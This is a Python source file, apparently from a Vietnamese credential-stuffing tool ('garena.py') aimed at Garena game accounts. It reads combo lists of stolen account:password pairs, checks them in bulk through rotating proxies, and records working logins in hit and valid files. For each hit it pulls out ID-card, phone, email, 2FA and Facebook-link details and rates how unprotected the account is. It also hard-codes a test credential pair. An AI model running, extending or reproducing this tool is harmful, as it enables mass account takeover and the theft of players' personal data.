        if ts <= 0 or ts < 946_684_800:
            return None
        try:
            return _dt.datetime.fromtimestamp(ts)
        except Exception:
            return None
    s = str(value).strip()
    for fmt in (
        "%Y-%m-%d %H:%M:%S",
        "%d-%m-%Y %H:%M",
        "%d-%m-%Y %H:%M:%S",
        "%d/%m/%Y %H:%M",
        "%d/%m/%Y %H:%M:%S",
        "%H:%M:%S %d/%m/%Y",
        "%H:%M:%S %d-%m-%Y",
        "%H:%M %d-%m-%Y",
        "%Y-%m-%dT%H:%M:%S",
    ):
        try:
            dt = _dt.datetime.strptime(s, fmt)
            if dt.year < 2000:
                return None
            return dt
        except Exception:
            continue
    return None


def _fmt_last_login(ts_str: str) -> str:
    """Format last login as relative date like 'Hôm Nay (HH:MM:SS dd/mm/yyyy)'."""
    if not ts_str:
        return "N/A"
    dt = _parse_dt_any(ts_str)
    if not dt:
        return str(ts_str)
    if dt.year < 2010:
        return "Chưa từng đăng nhập"
    return _fmt_relative_dt(dt)


def _fmt_relative_dt(dt: _dt.datetime, now: _dt.datetime = None) -> str:
    if dt is None:
        return ""
    try:
        if dt.year < 2000:
            return ""
    except Exception:
        return ""
    """Relative Vietnamese label + absolute clock."""
    now = now or _dt.datetime.now()
    if dt.year < 2010:
        return "Chưa từng đăng nhập"
    time_part = dt.strftime("%H:%M:%S %d/%m/%Y")
    try:
        delta_sec = int((now - dt).total_seconds())
    except Exception:
        return time_part
    if delta_sec < 0:
        delta_sec = 0
    if delta_sec < 60:
        return f"Vừa xong ({time_part})"
    if delta_sec < 3600:
        return f"{max(1, delta_sec // 60)} phút trước ({time_part})"
    if dt.date() == now.date():
        h = max(1, delta_sec // 3600)
        return f"Hôm Nay · {h}h trước ({time_part})"
    if dt.date() == (now.date() - _dt.timedelta(days=1)):
        return f"Hôm Qua ({time_part})"
    days = (now.date() - dt.date()).days
    if days <= 7:
        return f"{days} ngày trước ({time_part})"
    if days <= 30:
        return f"{max(1, days // 7)} tuần trước ({time_part})"
    if days <= 365:
        return f"{max(1, days // 30)} tháng trước ({time_part})"
    years = max(1, days // 365)
    return f"{years} năm trước ({time_part})"


def _is_account_center_source(game: str) -> bool:
    g = (game or "").strip().lower()
    return ("account center" in g) or ("account.garena" in g) or (g in {"ac", "account"})


def _resolve_best_last_login(h: dict) -> dict:
    """
    Chọn lần đăng nhập chuẩn (mới nhất, ưu tiên activity thật):
      1) login_history (bỏ Garena Account Center nếu còn entry khác)
      2) last_session_time + IP
      3) TCP last_login (CMD 276 — hay cũ hơn thực tế)
    Never raises (Windows Errno 22 safe).
    """
    if not isinstance(h, dict):
        return {}
    candidates = []

    try:
        for item in (h.get("login_history") or []):
            if not isinstance(item, dict):
                continue
            ts = _norm_unix_ts(item.get("ts") or 0)
            if not ts:
                ts = _safe_dt_to_ts(_parse_dt_any(item.get("time")))
            if not ts or ts < 946_684_800:
                continue
            game = (item.get("game") or "").strip()
            candidates.append({
                "ts": ts,
                "source": game or "Login history",
                "ip": (item.get("ip") or "").strip(),
                "country": (item.get("country") or "").strip(),
                "kind": "history",
                "is_ac": _is_account_center_source(game),
            })

        sess_dt = _parse_dt_any(h.get("last_session_time"))
        ts_sess = _safe_dt_to_ts(sess_dt)
        if ts_sess:
            candidates.append({
                "ts": ts_sess,
                "source": "Garena Session",
                "ip": (h.get("last_session_ip") or "").strip(),
                "country": (h.get("last_session_country") or "").strip(),
                "kind": "session",
                "is_ac": False,
            })

        ll_dt = _parse_dt_any(h.get("last_login"))
        ts_ll = _safe_dt_to_ts(ll_dt)
        if ts_ll:
            candidates.append({
                "ts": ts_ll,
                "source": "Garena TCP",
                "ip": "",
                "country": "",
                "kind": "tcp",
                "is_ac": False,
            })

        if not candidates:
            return {}

        real = [c for c in candidates if not c.get("is_ac")]
        pool = real if real else candidates
        best = max(pool, key=lambda c: c.get("ts") or 0)
        ts_best = _norm_unix_ts(best.get("ts") or 0)
        if not ts_best or ts_best < 946_684_800:
            return {}
        try:
            dt = _dt.datetime.fromtimestamp(ts_best)
        except (OSError, OverflowError, ValueError):
            return {}
        rel = _fmt_relative_dt(dt)
        bits = [rel]
        if best.get("source"):
            bits.append(best["source"])
        if best.get("ip"):
            cc = best.get("country") or ""
            bits.append(f"{best['ip']}" + (f" [{cc}]" if cc else ""))
        display = " · ".join(bits)
        dt_str = _safe_fromtimestamp(ts_best) or dt.strftime("%Y-%m-%d %H:%M:%S")
        return {
            "ts": ts_best,
            "display": display,
            "relative": rel,
            "source": best.get("source") or "",
            "ip": best.get("ip") or "",
            "country": best.get("country") or "",
            "dt_str": dt_str or "",
        }
    except Exception:
        return {}


def _finalize_hit_meta(result: dict) -> None:
    """Attach chuẩn last-login after all info sources merged."""
    if not isinstance(result, dict) or result.get("status") != "HIT":
        return
    try:
        # Ẩn created_time epoch rác
        gc = str(result.get("garena_created") or "")
        if "1970" in gc or "1969" in gc:
            result.pop("garena_created", None)
        meta = _resolve_best_last_login(result)
        if meta:
            result["_last_login_meta"] = meta
            result["last_login_best"] = meta.get("display") or ""
            result["last_login_ts"] = meta.get("ts") or 0
            if meta.get("dt_str"):
                result["last_login_resolved"] = meta["dt_str"]
    except Exception:
        pass

def _security_bindings_all_no(h: dict) -> bool:
    """True khi Email/SĐT/Pass/FB đều No (profile trống — có thể do proxy block)."""
    if not isinstance(h, dict):
        return True
    email_v = h.get('email_v', 0) or 0
    email_verified = h.get('email_verified', False)
    masked_email = str(h.get('masked_email', '') or '').strip()
    has_email = bool(email_verified or email_v > 0)
    if masked_email and masked_email.replace('*', '').replace('@', '').replace('.', ''):
        has_email = True

    mobile_bound = h.get('mobile_bound', False)
    masked_phone = str(h.get('masked_phone', '') or '').strip()
    prefill_phone = str(h.get('aov_prefill_mobile') or '').strip()
    has_phone = bool(mobile_bound or masked_phone or prefill_phone)

    fb_uid = str(h.get('fb_uid') or h.get('fb_uid_login') or '').strip()
    fb_name = str(h.get('fb_account_name') or '').strip()
    has_fb = bool(h.get('fb_linked', False) or fb_uid or fb_name)

    has_pass = bool(h.get('password_set', False))
    return not (has_email or has_phone or has_fb or has_pass)


def _needs_info_recheck(h: dict) -> bool:
    """
    HIT bị rate-limit/block khi lấy info → Email/SĐT/Pass/FB = No giả
    hoặc 'Acc Trắng (fetch thiếu — check lại)'. Nên đổi proxy check lại.

    Rule cứng: không có _acct_sec_ok (account/init fail) → BẮT BUỘC recheck.
    Khi _acct_sec_ok=True: tin profile (kể cả Acc Trắng all-No), không recheck.
    Không demote status HIT → ERROR; chỉ báo cần recheck/merge.
    """
    if not isinstance(h, dict) or h.get('status') != 'HIT':
        return False
    # Explicit flag set by fetch path
    if h.get('_info_fetch_incomplete') or h.get('_fetch_incomplete'):
        return True
    if h.get('_fetch_blocked') and not h.get('_acct_sec_ok'):
        return True
    if h.get('_needs_proxy_recheck') and not h.get('_acct_sec_ok'):
        return True
    # account.garena.com fail → không tin Email/SĐT/CCCD/2FA, phải đổi proxy
    if not h.get('_acct_sec_ok'):
        return True
    return False


def _derive_tinh_trang(h: dict) -> str:
    """Derive account status description from bindings."""
    pw = h.get('password_set', False)
    account_secured = bool(h.get('account_secured'))
    
    # Email: chỉ tính là DÍNH MAIL khi đã xác thực (verified)
    try:
        email_v = int(h.get('email_v', 0) or 0)
    except Exception:
        email_v = 0
    email_verified = bool(h.get('email_verified')) or (email_v > 0)
    has_email = email_verified

    # SĐT
    mobile_bound = h.get('mobile_bound', False)
    masked_phone = str(h.get('masked_phone', '') or '').strip()
    prefill_phone = str(h.get('aov_prefill_mobile') or '').strip()
    has_phone = mobile_bound or bool(masked_phone) or bool(prefill_phone)

    fb_uid = str(h.get('fb_uid') or h.get('fb_uid_login') or '').strip()
    fb_name = str(h.get('fb_account_name') or '').strip()
    fb = bool(h.get('fb_linked', False) or fb_uid or fb_name)
    idcard = str(h.get('idcard', '') or '').strip()
    cccd = bool(idcard.replace('*', '').replace('-', '').replace(' ', ''))
    
    # 2FA / Authen: chỉ tính khi Authenticator app thật sự bật
    try:
        auth_en = int(h.get('authenticator_enable', 0) or 0)
    except Exception:
        auth_en = 0
    try:
        tsv = int(h.get('two_step_verify', 0) or 0)
    except Exception:
        tsv = 0
    auth = bool(auth_en > 0 or tsv > 1)

    parts = []
    if has_phone:   parts.append('SĐT')
    if has_email:   parts.append('Mail')
    if fb:          parts.append('FB')
    if cccd:        parts.append('CCCD')
    if auth:        parts.append('2FA')
    if pw:          parts.append('Pass')
    if account_secured and not parts:
        parts.append('Secured')
    
    # BAN status (aov_banned = 'YES'/'NO' from kientuong)
    is_banned = _is_yes(h.get('aov_banned', ''))

    suspicious = int(h.get('suspicious', 0) or 0)

    total = len(parts)
    if total == 0:
        if h.get('_info_fetch_incomplete') or _needs_info_recheck(h):
            base = 'Acc Trắng (fetch thiếu — check lại)'
        else:
            base = 'Acc Trắng'
    elif total >= 4:
        base = 'Full Info'
    else:
        base = 'Acc Dính ' + ' + '.join(parts)

    suffix = []
    if is_banned:
        suffix.append('BAN')
    if suspicious:
        suffix.append('Suspicious')
    if suffix:
        return base + ' [' + ' + '.join(suffix) + ']'
    return base

def _normalize_country(code: str) -> str:
    if not code:
        return "UNKNOWN"
    raw = str(code).strip().upper()
    raw_ascii = unicodedata.normalize("NFKD", raw).encode("ascii", "ignore").decode("ascii")
    raw_ascii = re.sub(r"[^A-Z0-9]+", " ", raw_ascii).strip()
    vn_values = {"VN", "84", "+84", "VIETNAM", "VIET NAM", "VIET_NAM"}
    if raw in vn_values or raw_ascii in {"VN", "84", "VIETNAM", "VIET NAM"}:
        return "VIETNAM"
    return "UNKNOWN"


def _is_vietnam_result(r: dict) -> bool:
    """True nếu result xác định được là VN. Non-VN HIT bị loại khỏi log/stats."""
    if not isinstance(r, dict):
        return False
    ctry = _normalize_country(r.get("country") or "")
    if ctry == "VIETNAM":
        return True
    for key in ("country_code", "acc_country", "region", "last_session_country", "region_display"):
        n = _normalize_country(r.get(key) or "")
        if n == "VIETNAM":
            return True
    for key in ("aov_prefill_mobile", "masked_phone"):
        phone = str(r.get(key) or "").strip()
        if phone.startswith("+84") or phone.startswith("84 ") or re.match(r"^\+?84\d", phone):
            return True
    # HIT đã có dấu hiệu country/region mà không phải VN → non-VN
    if r.get("status") == "HIT" and (r.get("country") or r.get("region") or r.get("country_code")):
        return ctry == "VIETNAM"
    # Lỗi/timeout/DIE chưa biết nước — không coi là non-VN (vẫn đếm error/die)
    if r.get("status") in (
        "ERROR", "TIMEOUT", "PROXY_FAIL", "PORT_BLOCKED", "CAPTCHA",
        "INVALID", "NOT_FOUND", "MISS", "BANNED", "SEC_BANNED",
    ):
        return True
    return ctry == "VIETNAM"


def _ensure_vn_country_field(r: dict) -> None:
    """
    Nếu HIT đã được nhận là VN (SĐT +84 / region / …) mà field country trống/UNKNOWN,
    gán country=VIETNAM để _save_result không bỏ sót phân loại file.
    """
    if not isinstance(r, dict) or r.get("status") != "HIT":
        return
    if not _is_vietnam_result(r):
        return
    if _normalize_country(r.get("country") or "") == "VIETNAM":
        return
    r["country"] = "VIETNAM"
    if not (r.get("region") or "").strip():
        r["region"] = "VIETNAM"

def _fold_rank_text(s: str) -> str:
    """ASCII-fold rank text for matching."""
    t = unicodedata.normalize("NFKD", str(s or "").lower()).encode("ascii", "ignore").decode("ascii")
    t = re.sub(r"[_\-]+", " ", t)
    t = re.sub(r"[^a-z0-9.\s]", " ", t)
    return re.sub(r"\s+", " ", t).strip()


def _is_master_or_legend_rank(rank_raw: str) -> bool:
    f = _fold_rank_text(rank_raw)
    return (
        ("cao thu" in f)
        or ("chien tuong" in f)
        or ("chien than" in f)
        or ("thach dau" in f)
    )


def _rank_base_name(rank_raw: str) -> str:
    """
    Tên rank không kèm số sao.
    Giữ bậc La Mã (IV/III/…) — chỉ bỏ suffix 'N sao' hoặc số sao Ả Rập sau Cao Thủ.
    """
    s = str(rank_raw or "").strip()
    if not s:
        return ""
    # "T.Anh IV 3 sao" / "Cao Thủ 12 sao"
    s = re.sub(r"\s+\d{1,3}\s*sao\s*$", "", s, flags=re.I).strip()
    # "Cao Thủ 12" — strip trailing digits only for master/legend
    if _is_master_or_legend_rank(s):
        s = re.sub(r"\s+\d{1,3}$", "", s).strip()
    return s


def _extract_rank_stars(rank_raw: str, explicit: int = 0) -> int:
    """
    Lấy số sao:
      1) explicit aov_rank_stars
      2) suffix 'N sao'
      3) 'Cao Thủ N' / 'Chiến Tướng N'
    Không lấy La Mã IV/III làm sao.
    """
    try:
        ex = int(explicit or 0)
    except Exception:
        ex = 0
    if ex > 0:
        return ex
    s = str(rank_raw or "").strip()
    if not s:
        return 0
    m = re.search(r"(\d{1,3})\s*sao\s*$", s, flags=re.I)
    if m:
        n = int(m.group(1))
        return n if 1 <= n <= 99 else 0
    if _is_master_or_legend_rank(s):
        m2 = re.search(r"(\d{1,2})\s*$", s)
        if m2:
            n = int(m2.group(1))
            if 1 <= n <= 99:
                return n
    return 0


def _rank_display(rank_raw: str, stars: int = 0) -> str:
    """
    Format rank chuẩn:
      T.Anh IV 2 sao | Cao Thủ 12 sao | Vàng I 3 sao
    """
    rank = str(rank_raw or "").strip()
    if not rank:
        return ""
    stars_n = _extract_rank_stars(rank, stars)
    base = _rank_base_name(rank) or rank
    if stars_n > 0:
        return f"{base} {stars_n} sao"
    return base


def _apply_rank_to_result(result: dict, rank_name: str = "", rank_id=None,
                          rank_stars: int = 0, rank_entry: dict = None,
                          source: str = "") -> None:
    """
    Ghi aov_rank / aov_rank_stars.
    - Rank name = tên bậc (K.Cương III), không bắt buộc nhúng 'N sao' vào chuỗi
    - aov_rank_stars = max(old, new) — higher-is-better, không demote 5→1 / 4→1
    """
    if not isinstance(result, dict):
        return
    name = (rank_name or "").strip() or str(result.get("aov_rank") or "").strip()
    try:
        new_stars = int(rank_stars if rank_stars is not None else 0)
    except Exception:
        new_stars = 0
    if not new_stars:
        new_stars = _extract_rank_stars(name, 0) or _extract_rank_stars(
            result.get("aov_rank") or "", 0
        )
    try:
        old_stars = int(result.get("aov_rank_stars") or 0)
    except Exception:
        old_stars = 0
    # Higher-is-better: weekly 4 rồi kientuong 1 → giữ 4
    stars = max(int(new_stars or 0), int(old_stars or 0))
    base = _rank_base_name(name) or _rank_base_name(result.get("aov_rank") or "") or name
    if not base and not stars:
        return
    # id/entry/name: chỉ cập nhật khi nguồn mới không kém sao hơn (hoặc field còn trống)
    if rank_id is not None and (result.get("aov_rank_id") is None or new_stars >= old_stars):
        result["aov_rank_id"] = rank_id
    if rank_entry is not None and (not result.get("aov_rank_entry") or new_stars >= old_stars):
        result["aov_rank_entry"] = rank_entry
    if stars > 0:
        result["aov_rank_stars"] = stars
    elif "aov_rank_stars" not in result:
        result["aov_rank_stars"] = 0
    if base:
        if (
            not result.get("aov_rank")
            or new_stars >= old_stars
            or not _rank_base_name(result.get("aov_rank") or "")
        ):
            result["aov_rank"] = base
    if source:
        if new_stars > old_stars or not result.get("aov_rank_source") or old_stars <= 0:
            result["aov_rank_source"] = source


def _extract_master_stars(rank_raw: str) -> int:
    """Alias — lấy số sao từ chuỗi rank (mọi tier, ưu tiên Cao Thủ)."""
    return _extract_rank_stars(rank_raw, 0)

# ── Bulk loader ───────────────────────────────────────────────────────────────
def _format_hit_line(h: dict) -> str:
    """Format a HIT result in pipe-separated format with detailed skin names and info."""
    if not isinstance(h, dict):
        return ""
    sk = h.get('aov_skins') or {}
    if not isinstance(sk, dict):
        sk = {}

    acc = str(h.get('account') or '').strip()
    pw = str(h.get('password') or '').strip()
    parts = [f"{acc}:{pw}"]

    # UID
    uid = h.get('uid')
    if uid is not None and str(uid).strip():
        parts.append(f"UID : {uid}")

    # NAME
    name = (h.get('aov_name') or h.get('nickname') or '').strip()
    if name:
        parts.append(f"NAME : {name}")

    # RANK
    aov_rank = (h.get('aov_rank') or '').strip()
    if aov_rank:
        rank_base = _rank_base_name(aov_rank) or aov_rank
        try:
            stars = int(h.get('aov_rank_stars') or 0)
        except Exception:
            stars = 0
        if not stars:
            stars = _extract_master_stars(aov_rank) or 0
        if stars > 0:
            parts.append(f"RANK : {rank_base} [{stars} Sao]")
        else:
            parts.append(f"RANK : {rank_base}")

    # LEVEL
    aov_lv = h.get('aov_level')
    if aov_lv is not None and str(aov_lv).strip() and str(aov_lv) != '0':
        parts.append(f"LEVEL : {aov_lv}")

    # TƯỚNG
    champs = sk.get('total_champs')
    if champs is not None:
        parts.append(f"TƯỚNG : {champs}")

    # SKIN
    skins = sk.get('total_skins')
    if skins is not None:
        parts.append(f"SKIN : {skins}")

    # QH
    cp = sk.get('cp')
    if cp is not None:
        parts.append(f"QH : {cp}")

    # LỊCH SỬ NẠP
    nap = h.get('topup') or h.get('lich_su_nap') or h.get('nap_history') or h.get('total_topup')
    if nap is not None:
        parts.append(f"LỊCH SỬ NẠP : {nap}")

    # SÒ
    try:
        shells = int(h.get('shells', 0) or 0)
    except Exception:
        shells = 0
    parts.append(f"SÒ : {shells}")

    # CCCD
    idcard = (h.get('idcard') or '').strip()
    if idcard and idcard.replace('*', '').replace('-', ''):
        parts.append(f"CCCD : YES [{idcard}]")
    else:
        parts.append("CCCD : NO")

    # EMAIL
    masked_email = (h.get('masked_email') or '').strip()
    email_v = h.get('email_v', 0)
    try:
        ok_mail = bool(h.get('email_verified')) or bool(int(email_v or 0))
    except Exception:
        ok_mail = bool(h.get('email_verified'))
    has_m_email = bool(masked_email and masked_email.replace('*', '').replace('@', '').replace('.', ''))
    if has_m_email:
        status_mail = "ĐÃ XÁC THỰC" if ok_mail else "CHƯA XÁC THỰC"
        prefix_mail = "YES" if ok_mail else "NO"
        parts.append(f"EMAIL : {prefix_mail} [{status_mail}] [{masked_email}]")
    elif ok_mail:
        parts.append("EMAIL : YES [ĐÃ XÁC THỰC]")
    else:
        parts.append("EMAIL : NO")

    # AUTHEN
    try:
        auth_en = int(h.get('authenticator_enable', 0) or 0)
    except Exception:
        auth_en = 0
    try:
        two_step = int(h.get('two_step_verify', 0) or 0)
    except Exception:
        two_step = 0
    if auth_en > 0:
        parts.append("AUTHEN : YES")
    elif two_step > 1:
        parts.append("AUTHEN : YES [2FA]")
    else:
        parts.append("AUTHEN : NO")

    # SĐT
    prefill_phone = (h.get('aov_prefill_mobile') or '').strip()
    masked_phone = (h.get('masked_phone') or '').strip()
    best_phone = prefill_phone or masked_phone
    if best_phone:
        parts.append(f"SĐT : YES [{best_phone}]")
    elif h.get('mobile_bound'):
        parts.append("SĐT : YES")
    else:
        parts.append("SĐT : NO")

    # FB
    try:
        _finalize_fb_fields(h)
    except Exception:
        pass
    fb_uid = _normalize_fb_uid(h.get('fb_uid') or h.get('fb_uid_login') or h.get('fb_uid_from_init') or '')
    fb_linked = bool(h.get('fb_linked') or fb_uid or h.get('fb_account_name'))
    if fb_uid:
        parts.append(f"FB : LIVE [{fb_uid}]")
    elif fb_linked:
        parts.append("FB : LIVE")
    else:
        parts.append("FB : NO")

    # BAND
    ban_raw = h.get('aov_banned', 'NO')
    parts.append(f"BAND : {'YES' if _is_yes(ban_raw) else 'NO'}")

    # REGION
    reg = (h.get('region_display') or h.get('region') or h.get('country') or '').strip()
    if reg:
        parts.append(f"REGION : {reg.upper()}")

    # ĐĂNG NHẬP GẦN NHẤT
    ll_best = (h.get('last_login_best') or '').strip()
    if not ll_best and h.get('status') == 'HIT':
        try:
            _finalize_hit_meta(h)
        except Exception:
            pass
        ll_best = (h.get('last_login_best') or '').strip()
    ll = ll_best or h.get('last_login_resolved') or h.get('last_login') or ''
    if ll:
        parts.append(f"ĐĂNG NHẬP GẦN NHẤT : {ll}")

    # TẦN SUẤT ONLINE
    freq = (h.get('online_freq') or h.get('tan_suat_online') or '').strip()
    if freq:
        parts.append(f"TẦN SUẤT ONLINE : {freq.upper()}")

    # SENSITIVE OPS / ĐỔI GẦN NHẤT
    change_mail = h.get('last_email_change') or h.get('doi_email_gan_nhat')
    if change_mail:
        parts.append(f"ĐỔI EMAIL GẦN NHẤT : {change_mail}")

    change_phone = h.get('last_phone_change') or h.get('doi_sdt_gan_nhat')
    if change_phone:
        parts.append(f"ĐỔI SĐT GẦN NHẤT : {change_phone}")

    change_pass = h.get('last_password_change') or h.get('doi_password_gan_nhat')
    if change_pass:
        parts.append(f"ĐỔI PASSWORD GẦN NHẤT : {change_pass}")

    # SKINS TIERS (SS, SSS, ANIME, OTHER)
    def _get_skin_names(key):
        lst = sk.get(key) or []
        if isinstance(lst, (list, tuple)):
            return [str(x) for x in lst if str(x).strip()]
        if isinstance(lst, str) and lst.strip():
            return [lst.strip()]
        return []

    try:
        ss_cnt = int(sk.get('ss', 0) or 0)
    except Exception:
        ss_cnt = 0
    ss_names = _get_skin_names('ss_list')
    if ss_cnt > 0 or ss_names:
        cnt = ss_cnt or len(ss_names)
        names_str = f" [{', '.join(ss_names)}]" if ss_names else ""
        parts.append(f"SS : {cnt}{names_str}")

    try:
        sss_cnt = int(sk.get('sss', 0) or 0)
    except Exception:
        sss_cnt = 0
    sss_names = _get_skin_names('sss_list')
    if sss_cnt > 0 or sss_names:
        cnt = sss_cnt or len(sss_names)
        names_str = f" [{', '.join(sss_names)}]" if sss_names else ""
        parts.append(f"SSS : {cnt}{names_str}")

    try:
        anime_cnt = int(sk.get('anime', 0) or 0)
    except Exception:
        anime_cnt = 0
    anime_names = _get_skin_names('anime_list')
    if anime_cnt > 0 or anime_names:
        cnt = anime_cnt or len(anime_names)
        names_str = f" [{', '.join(anime_names)}]" if anime_names else ""
        parts.append(f"ANIME : {cnt}{names_str}")

    try:
        other_cnt = int(sk.get('other', 0) or 0)
    except Exception:
        other_cnt = 0
    other_names = _get_skin_names('other_list')
    if other_cnt > 0 or other_names:
        cnt = other_cnt or len(other_names)
        names_str = f" [{', '.join(other_names)}]" if other_names else ""
        parts.append(f"OTHER : {cnt}{names_str}")

    # TÌNH TRẠNG
    try:
        tinh_trang = _derive_tinh_trang(h)
    except Exception:
        tinh_trang = ""
    if tinh_trang:
        parts.append(f"TÌNH TRẠNG : {tinh_trang.upper()}")

    return " | ".join(parts)

def load_combos(filepath: str):
    combos = []
    seen = set()
    with open(filepath, encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if not line: continue
            sep = "|" if "|" in line else ":"
            if sep in line:
                p = line.split(sep, 1)
                acc = p[0].strip()
                pw = p[1].strip()
                key = f"{acc}:{pw}"
                if key in seen:
                    continue
                seen.add(key)
                combos.append((acc, pw))
    return combos

def _save(filename: str, line: str, subdir: str = ""):
    """Append line to res/[subdir/]filename — flush+fsync khi có data_guard."""
    base = os.path.join("res", subdir) if subdir else "res"
    os.makedirs(base, exist_ok=True)
    path = os.path.join(base, filename)
    if _data_guard is not None:
        try:
            _data_guard.safe_append_line(path, line, dedupe=True, fsync=True)
            return
        except Exception:
            pass
    text = line if line.endswith("\n") else line + "\n"
    with _save_lock:
        with open(path, "a", encoding="utf-8", newline="\n") as f:
            f.write(text)
            f.flush()
            try:
                os.fsync(f.fileno())
            except Exception:
                pass


def _sanitize_result_for_save(r: dict) -> dict:
    """Chuẩn hoá / chặn fake field trước khi ghi file."""
    if not isinstance(r, dict):
        return {}
    out = dict(r)
    try:
        _finalize_hit_meta(out)
    except Exception:
        pass
    if _data_guard is not None:
        try:
            out = _data_guard.sanitize_hit_result(out)
            return out
        except Exception:
            pass
    # fallback nhẹ khi thiếu data_guard
    rk = str(out.get("aov_rank") or "").strip()
    if rk.isdigit():
        if out.get("aov_rank_id") is None:
            try:
                out["aov_rank_id"] = int(rk)
            except Exception:
                pass
        out["aov_rank"] = ""
    return out


def _save_result(r: dict):
    """Save all results into a single result file without any sub-categorization."""
    r = _sanitize_result_for_save(r)
    acc = str(r.get("account") or "").strip()
    pw = str(r.get("password") or "").strip()
    acc_pw = f"{acc}:{pw}"
    status = r.get("status", "") or ""

    if status == "HIT":
        try:
            hit_line = _format_hit_line(r)
        except Exception as exc:
            hit_line = f"{acc_pw} | ERROR_FORMAT: {exc}"

        # Gộp toàn bộ kết quả vào 1 file to duy nhất (res/result.txt)
        _save("result.txt", hit_line)
        _save("hit.txt", hit_line)
        _save("valid.txt", acc_pw)

    elif status == "INVALID":
        _save("die.txt", acc_pw)
    elif status in ("ERROR", "TIMEOUT", "MISS"):
        detail = r.get("detail", "")
        if status == "MISS" and any(x in detail for x in ("PREPARE_FAIL result=101", "PREPARE_FAIL result=105", "PREPARE_FAIL result=174")):
            return
        _save("error.txt", acc_pw)

# ── Main ──────────────────────────────────────────────────────────────────────
def main():
    global _QUIET_BULK
    _print_banner()
    import threading
    args = sys.argv[1:]

    # Non-interactive usage / help (verification + scripting)
    if any(a in ("--help", "-h", "/?") for a in args):
        print("Usage: python garena.py <account> <password>")
        print("       python garena.py <combo_file.txt> [threads] [proxy.txt]")
        print("       python garena.py --test-login")
        print("       python garena.py --help")
        print("  threads default = 5")
        print("  Env: GARENA_API_DUMP=1  → dump raw API payloads to res/api_dumps/")
        print("       GARENA_API_DUMP_DIR=<path>  → custom dump directory")
        print("  Fetch order after login:", " → ".join(INFO_FETCH_ORDER[:6]), "...")
        return

    # Strip info flags
    test_login = any(a in ("--test-login", "-t") for a in args)
    args = [a for a in args if a not in ('--info', '-i', '--test-login', '-t')]

    if test_login:
        account = input("Account: ").strip()
        password = input("Password: ").strip()
        use_proxy = input("Proxy file (Enter để bỏ qua): ").strip()
        proxy = None
        if use_proxy:
            proxy_path = use_proxy if os.path.isfile(use_proxy) else os.path.join("combo", use_proxy)
            if os.path.isfile(proxy_path):
                load_proxies(proxy_path)
                proxy = _next_proxy()
        r = check_login(account, password, fetch_info=True, proxy=proxy, debug=True)
        # Luôn hiện HIT box + khối CHI TIẾT (SessKey/SĐT/Rank/Skin/…)
        _print_result(r, verbose=True, force_box=True)
        if r.get("status") == "HIT":
            _save_result(r)
            print(_c(C.GREEN, "  -> saved to res/"))
        return

    if not args:
        print("Chọn chức năng:")
        print("1. Test login bug (tommy199999999:quang098)")
        print("2. Check combo file")
        mode = input("Nhập số (mặc định 2): ").strip() or "2"

        if mode == "1":
            account = "hd.dzi"
            password = "Huydz@1234231"
            print(f"Đang test login bug với {account}:{password}")
            use_proxy = input("Proxy file (Enter để bỏ qua): ").strip()
            proxy = None
            if use_proxy:
                proxy_path = use_proxy if os.path.isfile(use_proxy) else os.path.join("combo", use_proxy)
                if os.path.isfile(proxy_path):
                    load_proxies(proxy_path)
                    proxy = _next_proxy()

            r = check_login(account, password, fetch_info=True, proxy=proxy, debug=True)
            _print_result(r, verbose=True, force_box=True)
            if r.get("status") == "HIT":
                _save_result(r)
                print(_c(C.GREEN, "  -> saved to res/"))
            return

        os.makedirs("combo", exist_ok=True)
        files = [f for f in os.listdir("combo") if f.lower().endswith(".txt")]
        files.sort()
        if not files:
            print("Không có file .txt trong thư mục combo/")
            return
        print("Chọn file combo:")
        for i, f in enumerate(files, 1):
            print(f"{i}. {f}")
        while True:
            c = input("Nhập số: ").strip()
            if c.isdigit() and 1 <= int(c) <= len(files):
                break
        combo_arg = os.path.join("combo", files[int(c) - 1])
        t = input("Threads (mặc định 5): ").strip()
        threads = int(t) if t.isdigit() and int(t) > 0 else 5
        proxy_in = input("Proxy file (Enter để bỏ qua): ").strip()
        if proxy_in:
            proxy_file = proxy_in if os.path.isfile(proxy_in) else os.path.join("combo", proxy_in)
            args = [combo_arg, str(threads), proxy_file] if os.path.isfile(proxy_file) else [combo_arg, str(threads)]
        else:
            args = [combo_arg, str(threads)]

    combo_arg = args[0] if args else ""
    combo_file = combo_arg if combo_arg and os.path.isfile(combo_arg) else ""
    if not combo_file and combo_arg:
        combo_in_folder = os.path.join("combo", combo_arg)
        if os.path.isfile(combo_in_folder):
            combo_file = combo_in_folder

    if combo_file:
        # Bulk mode: python garena.py acc.txt [threads] [proxy.txt]
        # Any integer arg = threads, any extra file arg = proxy
        threads    = 5
        proxy_file = None
        for a in args[1:]:
            if a.isdigit():
                threads = max(1, int(a))
            elif os.path.isfile(a):
                proxy_file = a

        if proxy_file:
            load_proxies(proxy_file)
            print(f"Loaded {len(_proxy_list)} proxies from {proxy_file}")
            print(_c(C.YELLOW, "Loc proxy chet (TCP)..."))
            validate_proxies_tcp(print_fn=print, batch_size=100, timeout=3)
            if _proxy_list:
                print(_c(C.YELLOW, f"Kiem tra proxy qua {_GARENA_PROBE_URL} ..."))
                validate_proxies_garena(print_fn=print)
        else:
            print(_c(C.YELLOW, f"Khong proxy: bat che do direct-connect on dinh, timeout={_DIRECT_LOGIN_TIMEOUT}s, active<={_DIRECT_MAX_WORKERS}."))
            _resolve_host_ip()

        combos = load_combos(combo_file)
        
        # ── Lọc bỏ acc đã có trong thư mục res/ ─────────────────────────────
        _existing_combos = set()
        if os.path.isdir("res"):
            print(_c(C.YELLOW, "Đang quét các file trong res/ để lọc trùng lặp..."))
            for root, dirs, files in os.walk("res"):
                for f in files:
                    fl = f.lower()
                    if not (fl.endswith(".txt") or fl.endswith(".json") or fl.endswith(".jsonl")):
                        continue
                    try:
                        with open(os.path.join(root, f), 'r', encoding='utf-8', errors='ignore') as fp:
                            for line in fp:
                                line = line.strip()
                                if not line:
                                    continue
                                # JSON hit line: {"Account":"user:pass",...}
                                if line.startswith("{"):
                                    try:
                                        obj = json.loads(line)
                                        acc_field = obj.get("Account") or obj.get("account") or ""
                                        if isinstance(acc_field, str) and ":" in acc_field:
                                            p = acc_field.split(":", 1)
                                            _existing_combos.add(f"{p[0].strip()}:{p[1].strip()}")
                                            continue
                                        if obj.get("account") and obj.get("password"):
                                            _existing_combos.add(
                                                f"{str(obj['account']).strip()}:{str(obj['password']).strip()}"
                                            )
                                            continue
                                    except Exception:
                                        pass
                                if '|' in line:
                                    p = line.split('|')
                                    left = p[0].strip()
                                    if ':' in left:
